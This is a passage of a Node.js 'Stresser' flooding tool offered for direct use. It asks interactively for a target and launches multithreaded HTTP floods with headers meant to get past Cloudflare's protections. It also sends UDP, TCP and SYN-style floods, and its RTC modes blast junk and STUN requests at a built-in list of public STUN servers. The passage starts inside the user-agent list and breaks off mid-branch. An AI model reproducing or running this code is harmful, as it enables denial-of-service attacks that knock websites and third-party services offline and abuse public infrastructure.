  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:83.0) Gecko/20100101 Firefox/83.0',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/82.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/81.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:82.0) Gecko/20100101 Firefox/82.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/81.0.0.0 Safari/537.36',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/81.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:81.0) Gecko/20100101 Firefox/81.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.1 Safari/605.1.15',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/79.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:80.0) Gecko/20100101 Firefox/80.0',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/79.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/78.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:79.0) Gecko/20100101 Firefox/79.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/78.0.0.0 Safari/537.36',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/78.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/77.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:78.0) Gecko/20100101 Firefox/78.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.0 Safari/605.1.15',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/76.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:77.0) Gecko/20100101 Firefox/77.0',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/76.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/75.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:76.0) Gecko/20100101 Firefox/76.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/75.0.0.0 Safari/537.36',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/75.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:75.0) Gecko/20100101 Firefox/75.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1 Safari/605.1.15',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/73.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:74.0) Gecko/20100101 Firefox/74.0',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/73.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/72.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:73.0) Gecko/20100101 Firefox/73.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/72.0.0.0 Safari/537.36',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/72.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:72.0) Gecko/20100101 Firefox/72.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Safari/605.1.15',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/70.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:71.0) Gecko/20100101 Firefox/71.0',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/70.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/69.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:70.0) Gecko/20100101 Firefox/70.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/69.0.0.0 Safari/537.36',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/69.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/68.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:69.0) Gecko/20100101 Firefox/69.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/13.1 Safari/605.1.15',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/67.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:68.0) Gecko/20100101 Firefox/68.0',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/67.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/66.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:67.0) Gecko/20100101 Firefox/67.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/66.0.0.0 Safari/537.36',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/66.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/65.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:66.0) Gecko/20100101 Firefox/66.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/13.0 Safari/605.1.15',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/64.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:65.0) Gecko/20100101 Firefox/65.0',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/64.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/63.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:64.0) Gecko/20100101 Firefox/64.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/63.0.0.0 Safari/537.36',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/63.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/62.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:63.0) Gecko/20100101 Firefox/63.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.1 Safari/605.1.15',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/61.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:62.0) Gecko/20100101 Firefox/62.0',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/61.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/60.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:61.0) Gecko/20100101 Firefox/61.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/60.0.0.0 Safari/537.36',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/60.0.0.0 Safari/537.36'
];

const workerScript = `
const https = require('https');
const http = require('http');
const dgram = require('dgram');
const net = require('net');
const { parentPort, workerData } = require('worker_threads');

const userAgents = ${JSON.stringify(userAgents)};

const getRandomUserAgent = () => {
  return userAgents[Math.floor(Math.random() * userAgents.length)];
};

const randomString = (length) => {
  const chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
  let result = '';
  for (let i = 0; i < length; i++) {
    result += chars.charAt(Math.floor(Math.random() * chars.length));
  }
  return result;
};

const randomPath = () => {
  const paths = [
    '/',
    '/index.php',
    '/wp-admin/',
    '/admin/',
    '/login',
    '/user/login',
    '/api/v1/users',
    '/api/v2/data',
    '/search',
    '/feed',
    '/sitemap.xml',
    '/robots.txt',
    '/wp-json/',
    '/graphql',
    '/api/endpoint',
    '/v1/status',
    '/status',
    '/health',
    '/ping',
    '/track',
    '/analytics',
    '/metrics',
    '/debug',
    '/test',
    '/?id=' + randomString(8),
    '/?q=' + randomString(6),
    '/?search=' + randomString(10),
    '/?page=' + Math.floor(Math.random() * 1000),
    '/?session=' + randomString(16),
    '/?token=' + randomString(32),
    '/?ref=' + randomString(8)
  ];
  return paths[Math.floor(Math.random() * paths.length)];
};

const randomMethod = () => {
  const methods = ['GET', 'POST', 'HEAD', 'OPTIONS'];
  return methods[Math.floor(Math.random() * methods.length)];
};

const cloudflareBypassHeaders = (hostname) => {
  const variants = [
    {
      'User-Agent': getRandomUserAgent(),
      'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
      'Accept-Language': 'en-US,en;q=0.9',
      'Accept-Encoding': 'gzip, deflate, br',
      'Connection': 'keep-alive',
      'Upgrade-Insecure-Requests': '1',
      'Sec-Fetch-Dest': 'document',
      'Sec-Fetch-Mode': 'navigate',
      'Sec-Fetch-Site': 'none',
      'Sec-Fetch-User': '?1',
      'Cache-Control': 'max-age=0',
      'DNT': '1'
    },
    {
      'User-Agent': getRandomUserAgent(),
      'Accept': '*/*',
      'Accept-Language': 'en-US,en;q=0.5',
      'Accept-Encoding': 'gzip, deflate',
      'Connection': 'keep-alive',
      'Referer': 'https://www.google.com/',
      'Sec-Fetch-Dest': 'empty',
      'Sec-Fetch-Mode': 'cors',
      'Sec-Fetch-Site': 'cross-site'
    },
    {
      'User-Agent': getRandomUserAgent(),
      'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
      'Accept-Language': 'en-US,en;q=0.5',
      'Accept-Encoding': 'gzip, deflate',
      'Connection': 'keep-alive',
      'Upgrade-Insecure-Requests': '1',
      'Pragma': 'no-cache',
      'Cache-Control': 'no-cache'
    },
    {
      'User-Agent': getRandomUserAgent(),
      'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
      'Accept-Language': 'en-US,en;q=0.9',
      'Accept-Encoding': 'gzip, deflate, br',
      'Connection': 'keep-alive',
      'DNT': '1',
      'Upgrade-Insecure-Requests': '1',
      'Sec-Fetch-Dest': 'document',
      'Sec-Fetch-Mode': 'navigate',
      'Sec-Fetch-Site': 'same-origin',
      'Sec-Fetch-User': '?1'
    },
    {
      'User-Agent': getRandomUserAgent(),
      'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
      'Accept-Language': 'en-GB,en;q=0.9,en-US;q=0.8',
      'Accept-Encoding': 'gzip, deflate, br',
      'Connection': 'keep-alive',
      'Sec-Fetch-Dest': 'document',
      'Sec-Fetch-Mode': 'navigate',
      'Sec-Fetch-Site': 'none',
      'Sec-Fetch-User': '?1',
      'Sec-Ch-Ua': '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
      'Sec-Ch-Ua-Mobile': '?0',
      'Sec-Ch-Ua-Platform': '"Windows"'
    },
    {
      'User-Agent': getRandomUserAgent(),
      'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
      'Accept-Language': 'en-US,en;q=0.5',
      'Accept-Encoding': 'gzip',
      'Connection': 'keep-alive',
      'Referer': hostname,
      'Cookie': '__cf_bm=placeholder; cf_clearance=placeholder'
    },
    {
      'User-Agent': getRandomUserAgent(),
      'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
      'Accept-Language': 'en-US,en;q=0.9',
      'Accept-Encoding': 'gzip, deflate, br',
      'Connection': 'keep-alive',
      'Upgrade-Insecure-Requests': '1',
      'Sec-Fetch-Dest': 'document',
      'Sec-Fetch-Mode': 'navigate',
      'Sec-Fetch-Site': 'same-origin',
      'Sec-Fetch-User': '?1',
      'Sec-Ch-Ua': '"Chromium";v="120", "Not_A Brand";v="99"',
      'Sec-Ch-Ua-Mobile': '?0',
      'Sec-Ch-Ua-Platform': '"Linux"'
    },
    {
      'User-Agent': getRandomUserAgent(),
      'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
      'Accept-Language': 'en-US,en;q=0.9',
      'Accept-Encoding': 'gzip, deflate, br',
      'Connection': 'keep-alive',
      'DNT': '1',
      'Sec-Fetch-Dest': 'document',
      'Sec-Fetch-Mode': 'navigate',
      'Sec-Fetch-Site': 'none',
      'Sec-Fetch-User': '?1',
      'Sec-Ch-Ua': '"Google Chrome";v="120", "Chromium";v="120", "Not_A Brand";v="99"',
      'Sec-Ch-Ua-Mobile': '?0',
      'Sec-Ch-Ua-Platform': '"macOS"'
    },
    {
      'User-Agent': getRandomUserAgent(),
      'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
      'Accept-Language': 'en-US,en;q=0.5',
      'Accept-Encoding': 'gzip, deflate',
      'Connection': 'keep-alive',
      'Cache-Control': 'no-cache',
      'Pragma': 'no-cache',
      'Upgrade-Insecure-Requests': '1'
    },
    {
      'User-Agent': getRandomUserAgent(),
      'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
      'Accept-Language': 'en-US,en;q=0.9',
      'Accept-Encoding': 'gzip, deflate, br',
      'Connection': 'keep-alive',
      'Sec-Fetch-Dest': 'document',
      'Sec-Fetch-Mode': 'navigate',
      'Sec-Fetch-Site': 'cross-site',
      'Sec-Fetch-User': '?1',
      'Referer': 'https://www.bing.com/'
    }
  ];
  return variants[Math.floor(Math.random() * variants.length)];
};

const { hostname, port, basePath, isHttps, requestDelay, numRequests, mode } = workerData;

let sent = 0;
let success = 0;
let failed = 0;

if (mode === 'udp') {
  const client = dgram.createSocket('udp4');
  const packet = Buffer.alloc(1400, randomString(1400));

  const sendUDP = () => {
    client.send(packet, port, hostname, (err) => {
      if (err) {
        failed++;
      } else {
        success++;
      }
      sent++;
      parentPort.postMessage({ type: 'update', success, failed, sent });
      if (sent < numRequests) {
        sendUDP();
      } else {
        client.close();
      }
    });
  };

  for (let i = 0; i < 50; i++) {
    sendUDP();
  }
} else if (mode === 'tcp') {
  const sendTCP = () => {
    const socket = new net.Socket();
    
    socket.connect(port, hostname, () => {
      success++;
      sent++;
      parentPort.postMessage({ type: 'update', success, failed, sent });
      socket.destroy();
      if (sent < numRequests) {
        sendTCP();
      }
    });

    socket.on('error', () => {
      failed++;
      sent++;
      parentPort.postMessage({ type: 'update', success, failed, sent });
      if (sent < numRequests) {
        sendTCP();
      }
    });

    socket.on('timeout', () => {
      socket.destroy();
      failed++;
      sent++;
      parentPort.postMessage({ type: 'update', success, failed, sent });
      if (sent < numRequests) {
        sendTCP();
      }
    });

    socket.setTimeout(5000);
  };

  for (let i = 0; i < 50; i++) {
    sendTCP();
  }
} else if (mode === 'tcp-syn') {
  const sendSynFlood = () => {
    const socket = new net.Socket();
    socket.setTimeout(100);
    
    socket.connect(port, hostname, () => {
      success++;
      sent++;
      parentPort.postMessage({ type: 'update', success, failed, sent });
    });

    socket.on('error', () => {
      failed++;
      sent++;
      parentPort.postMessage({ type: 'update', success, failed, sent });
    });

    socket.on('timeout', () => {
      socket.destroy();
      failed++;
      sent++;
      parentPort.postMessage({ type: 'update', success, failed, sent });
    });

    if (sent < numRequests) {
      sendSynFlood();
    }
  };

  for (let i = 0; i < 100; i++) {
    sendSynFlood();
  }
} else if (mode === 'rtc') {
  const stunServers = [
    'stun.l.google.com:19302',
    'stun1.l.google.com:19302',
    'stun2.l.google.com:19302',
    'stun3.l.google.com:19302',
    'stun4.l.google.com:19302',
    'stun.ekiga.net:3478',
    'stun.ideasip.com:3478',
    'stun.rixtelecom.se:3478',
    'stun.schlund.de:3478',
    'stun.voiparound.com:3478',
    'stun.voipbuster.com:3478',
    'stun.voipstunt.com:3478',
    'stun.voxgratia.org:3478',
    'stun.services.mozilla.com:3478',
    'stun.nextcloud.com:443',
    'stun.sipgate.net:10000',
    'stun.counterpath.com:3478',
    'stun.callwithus.com:3478',
    'stun.xten.com:3478',
    'stun.phoneserve.com:3478',
    'stun.siplogic.com:3478',
    'stun.numb.fr:3478',
    'stun.cheapvoip.com:3478',
    'stun.ipshka.com:3478'
  ];

  const createStunBindingRequest = () => {
    const transactionId = Buffer.alloc(12);
    for (let i = 0; i < 12; i++) {
      transactionId[i] = Math.floor(Math.random() * 256);
    }
    
    const magicCookie = Buffer.from([0x21, 0x12, 0xa4, 0x42]);
    const messageType = Buffer.from([0x00, 0x01]);
    const messageLength = Buffer.from([0x00, 0x00]);
    
    return Buffer.concat([messageType, messageLength, magicCookie, transactionId]);
  };

  const createStunAllocateRequest = () => {
    const transactionId = Buffer.alloc(12);
    for (let i = 0; i < 12; i++) {
      transactionId[i] = Math.floor(Math.random() * 256);
    }
    
    const magicCookie = Buffer.from([0x21, 0x12, 0xa4, 0x42]);
    const messageType = Buffer.from([0x00, 0x03]);
    const messageLength = Buffer.from([0x00, 0x00]);
    
    return Buffer.concat([messageType, messageLength, magicCookie, transactionId]);
  };

  const createRandomData = () => {
    const size = 100 + Math.floor(Math.random() * 500);
    const data = Buffer.alloc(size);
    for (let i = 0; i < size; i++) {
      data[i] = Math.floor(Math.random() * 256);
    }
    return data;
  };

  const sendRTC = () => {
    const useRandomServer = Math.random() > 0.3;
    const stunServer = useRandomServer 
      ? stunServers[Math.floor(Math.random() * stunServers.length)]
      : hostname + ':' + port;
    const [stunHost, stunPort] = stunServer.split(':');
    
    const client = dgram.createSocket('udp4');
    
    const requestType = Math.floor(Math.random() * 3);
    let packet;
    
    if (requestType === 0) {
      packet = createStunBindingRequest();
    } else if (requestType === 1) {
      packet = createStunAllocateRequest();
    } else {
      packet = createRandomData();
    }

    client.send(packet, parseInt(stunPort), stunHost, (err) => {
      if (err) {
        failed++;
      } else {
        success++;
      }
      sent++;
      parentPort.postMessage({ type: 'update', success, failed, sent });
      client.close();
      if (sent < numRequests) {
        sendRTC();
      }
    });

    client.on('error', () => {
      failed++;
      sent++;
      parentPort.postMessage({ type: 'update', success, failed, sent });
      client.close();
      if (sent < numRequests) {
        sendRTC();
      }
    });
  };

  for (let i = 0; i < 50; i++) {
    sendRTC();
  }
} else if (mode === 'rtc-all') {
  const stunServers = [
    'stun.l.google.com:19302',
    'stun1.l.google.com:19302',
    'stun2.l.google.com:19302',
    'stun3.l.google.com:19302',
    'stun4.l.google.com:19302',
    'stun.ekiga.net:3478',
    'stun.ideasip.com:3478',
    'stun.rixtelecom.se:3478',
    'stun.schlund.de:3478',
    'stun.voiparound.com:3478',
    'stun.voipbuster.com:3478',
    'stun.voipstunt.com:3478',
    'stun.voxgratia.org:3478',
    'stun.services.mozilla.com:3478',
    'stun.nextcloud.com:443',
    'stun.sipgate.net:10000',
    'stun.counterpath.com:3478',
    'stun.callwithus.com:3478',
    'stun.xten.com:3478',
    'stun.phoneserve.com:3478',
    'stun.siplogic.com:3478',
    'stun.numb.fr:3478',
    'stun.cheapvoip.com:3478',
    'stun.ipshka.com:3478'
  ];

  const createStunBindingRequest = () => {
    const transactionId = Buffer.alloc(12);
    for (let i = 0; i < 12; i++) {
      transactionId[i] = Math.floor(Math.random() * 256);
    }
    
    const magicCookie = Buffer.from([0x21, 0x12, 0xa4, 0x42]);
    const messageType = Buffer.from([0x00, 0x01]);
    const messageLength = Buffer.from([0x00, 0x00]);
    
    return Buffer.concat([messageType, messageLength, magicCookie, transactionId]);
  };

  const createStunAllocateRequest = () => {
    const transactionId = Buffer.alloc(12);
    for (let i = 0; i < 12; i++) {
      transactionId[i] = Math.floor(Math.random() * 256);
    }
    
    const magicCookie = Buffer.from([0x21, 0x12, 0xa4, 0x42]);
    const messageType = Buffer.from([0x00, 0x03]);
    const messageLength = Buffer.from([0x00, 0x00]);
    
    return Buffer.concat([messageType, messageLength, magicCookie, transactionId]);
  };

  const createRandomData = () => {
    const size = 100 + Math.floor(Math.random() * 500);
    const data = Buffer.alloc(size);
    for (let i = 0; i < size; i++) {
      data[i] = Math.floor(Math.random() * 256);
    }
    return data;
  };

  let serverIndex = 0;

  const sendRTCAll = () => {
    const stunServer = stunServers[serverIndex % stunServers.length];
    serverIndex++;
    const [stunHost, stunPort] = stunServer.split(':');
    
    const client = dgram.createSocket('udp4');
    
    const requestType = Math.floor(Math.random() * 3);
    let packet;
    
    if (requestType === 0) {
      packet = createStunBindingRequest();
    } else if (requestType === 1) {
      packet = createStunAllocateRequest();
    } else {
      packet = createRandomData();
    }

    client.send(packet, parseInt(stunPort), stunHost, (err) => {
      if (err) {
        failed++;
      } else {
        success++;
      }
      sent++;
      parentPort.postMessage({ type: 'update', success, failed, sent });
      client.close();
      if (sent < numRequests) {
        sendRTCAll();
      }
    });

    client.on('error', () => {
      failed++;
      sent++;
      parentPort.postMessage({ type: 'update', success, failed, sent });
      client.close();
      if (sent < numRequests) {
        sendRTCAll();
      }
    });
  };

  for (let i = 0; i < 60; i++) {
    sendRTCAll();
  }
} else {
  const protocol = isHttps ? https : http;

  const sendRequest = () => {
    const headers = cloudflareBypassHeaders(hostname);
    const method = randomMethod();
    const currentPath = basePath + randomPath();
    const options = {
      hostname: hostname,
      port: port,
      path: currentPath,
      method: method,
      headers: headers,
      timeout: 10000,
      rejectUnauthorized: false,
      secureProtocol: 'TLS_method',
      ciphers: 'ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384'
    };

    const req = protocol.request(options, (res) => {
      success++;
      sent++;
      parentPort.postMessage({ type: 'update', success, failed, sent });
      sendRequest();
    });

    req.on('error', () => {
      failed++;
      sent++;
      parentPort.postMessage({ type: 'update', success, failed, sent });
      sendRequest();
    });

    req.on('timeout', () => {
      req.destroy();
      failed++;
      sent++;
      parentPort.postMessage({ type: 'update', success, failed, sent });
      sendRequest();
    });

    if (method === 'POST') {
      const payload = JSON.stringify({
        data: randomString(10000),
        timestamp: Date.now(),
        random: Math.random(),
        extra: randomString(5000)
      });
      req.write(payload);
    }

    req.end();
  };

  for (let i = 0; i < 50; i++) {
    sendRequest();
  }
}
`;

const rl = readline.createInterface({
  input: process.stdin,
  output: process.stdout
});

let running = false;

process.on('SIGINT', () => {
  if (running) {
    console.log('\n\n\x1b[31mAttack cancelled by user.\x1b[90m');
    running = false;
    rl.close();
    process.exit(0);
  }
});

console.log('\x1b[31m[Stresser] \x1b[90mHTTP/UDP/TCP/RTC Request Flooder\n');

rl.question('\x1b[90mSelect attack mode [1=HTTP, 2=UDP, 3=TCP, 4=TCP-SYN, 5=RTC, 6=RTC-ALL]: ', (mode) => {
  const attackMode = mode.trim() === '2' ? 'udp' : mode.trim() === '3' ? 'tcp' : mode.trim() === '4' ? 'tcp-syn' : mode.trim() === '5' ? 'rtc' : mode.trim() === '6' ? 'rtc-all' : 'http';

  if (attackMode === 'udp') {
    rl.question('\x1b[90mEnter target IP: ', (ip) => {
      rl.question('\x1b[90mEnter target port: ', (portInput) => {
        rl.question('\x1b[90mEnter number of packets: ', (count) => {
          rl.question('\x1b[90mEnter number of threads (default ' + os.cpus().length + '): ', (threads) => {
            const numRequests = parseInt(count);
            const numThreads = parseInt(threads) || os.cpus().length;
            const port = parseInt(portInput);

            if (!ip || isNaN(port) || isNaN(numRequests) || numRequests <= 0) {
              console.log('\x1b[31mInvalid input. Exiting.');
              rl.close();
              return;
            }

            startAttack({
              hostname: ip,
              port: port,
              basePath: '',
              isHttps: false,
              mode: 'udp',
              numRequests,
              numThreads
            });
          });
        });
      });
    });
  } else if (attackMode === 'tcp') {
    rl.question('\x1b[90mEnter target IP: ', (ip) => {
      rl.question('\x1b[90mEnter target port: ', (portInput) => {
        rl.question('\x1b[90mEnter number of connections: ', (count) => {
          rl.question('\x1b[90mEnter number of threads (default ' + os.cpus().length + '): ', (threads) => {
            const numRequests = parseInt(count);
            const numThreads = parseInt(threads) || os.cpus().length;
            const port = parseInt(portInput);

            if (!ip || isNaN(port) || isNaN(numRequests) || numRequests <= 0) {
              console.log('\x1b[31mInvalid input. Exiting.');
              rl.close();
              return;
            }

            startAttack({
              hostname: ip,
              port: port,
              basePath: '',
              isHttps: false,
              mode: 'tcp',
              numRequests,
              numThreads
            });
          });
        });
      });
    });
  } else if (attackMode === 'tcp-syn') {
    rl.question('\x1b[90mEnter target IP: ', (ip) => {
      rl.question('\x1b[90mEnter target port: ', (portInput) => {
        rl.question('\x1b[90mEnter number of SYN packets: ', (count) => {
          rl.question('\x1b[90mEnter number of threads (default ' + os.cpus().length + '): ', (threads) => {
            const numRequests = parseInt(count);
            const numThreads = parseInt(threads) || os.cpus().length;
            const port = parseInt(portInput);

            if (!ip || isNaN(port) || isNaN(numRequests) || numRequests <= 0) {
              console.log('\x1b[31mInvalid input. Exiting.');
              rl.close();
              return;
            }

            startAttack({
              hostname: ip,
              port: port,
              basePath: '',
              isHttps: false,
              mode: 'tcp-syn',
              numRequests,
              numThreads
            });
          });
        });
      });
    });
  } else if (attackMode === 'rtc') {
    rl.question('\x1b[90mEnter target STUN server (default stun.l.google.com:19302): ', (server) => {
      rl.question('\x1b[90mEnter number of STUN requests: ', (count) => {
        rl.question('\x1b[90mEnter number of threads (default ' + os.cpus().length + '): ', (threads) => {
          const numRequests = parseInt(count);
          const numThreads = parseInt(threads) || os.cpus().length;
          
          const targetServer = server.trim() || 'stun.l.google.com:19302';
          const [host, port] = targetServer.split(':');
          const targetHost = host || 'stun.l.google.com';
          const targetPort = parseInt(port) || 19302;

          if (isNaN(numRequests) || numRequests <= 0) {
            console.log('\x1b[31mInvalid input. Exiting.');
            rl.close();
            return;
          }

          startAttack({
            hostname: targetHost,
            port: targetPort,
            basePath: '',
            isHttps: false,
            mode: 'rtc',
            numRequests,
            numThreads
          });
        });
      });
    });
  } else if (attackMode === 'rtc-all') {
    rl.question('\x1b[90mEnter number of STUN requests per server: ', (count) => {
      rl.question('\x1b[90mEnter number of threads (default ' + os.cpus().length + '): ', (threads) => {
        const numRequests = parseInt(count);
        const numThreads = parseInt(threads) || os.cpus().length;

        if (isNaN(numRequests) || numRequests <= 0) {
          console.log('\x1b[31mInvalid input. Exiting.');
          rl.close();
          return;
        }

        startAttack({
          hostname: 'all',
          port: 0,
          basePath: '',
          isHttps: false,
          mode: 'rtc-all',
          numRequests,
          numThreads
        });
      });
    });
  } else {
